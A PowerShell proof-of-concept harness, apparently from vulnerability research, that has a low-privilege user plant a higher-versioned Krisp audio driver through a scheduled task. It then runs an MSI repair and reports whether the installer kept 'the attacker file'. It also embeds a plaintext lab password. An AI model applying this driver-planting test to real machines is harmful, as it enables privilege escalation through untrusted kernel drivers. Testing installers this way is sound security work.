$ErrorActionPreference = 'Continue'
$pwPlain = 'Lab!Test#2026'
Remove-Item 'C:\temp\ver.out' -ErrorAction SilentlyContinue
schtasks /delete /tn lab_ver /f 2>&1 | Out-Null
schtasks /create /tn lab_ver /tr 'C:\temp\ver.bat' /sc once /st 23:59 /ru tester /rp $pwPlain /rl LIMITED /f 2>&1 | Out-Null
schtasks /run /tn lab_ver 2>&1 | Out-Null
Start-Sleep -Seconds 8
'=== tester placed the higher-versioned driver ==='
Get-Content 'C:\temp\ver.out' -ErrorAction SilentlyContinue
schtasks /delete /tn lab_ver /f 2>&1 | Out-Null

'=== repair ==='
$log = 'C:\temp\repair2.log'
Remove-Item $log -ErrorAction SilentlyContinue
$p = Start-Process msiexec.exe -ArgumentList '/fva','C:\temp\KrispDriverInstaller.msi','/qn','/l*v',$log -Wait -PassThru
'repair_exit=' + $p.ExitCode
Start-Sleep -Seconds 2

'=== outcome ==='
$f = 'C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.sys'
$i = Get-Item $f
'FINAL_SIZE=' + $i.Length
if ($i.Length -eq 81080) { 'VERDICT=MSI_REPLACED' } elseif ($i.Length -eq 177152) { 'VERDICT=MSI_KEPT_ATTACKER_FILE' } else { 'VERDICT=UNEXPECTED' }
'FinalVersion=' + $i.VersionInfo.FileVersion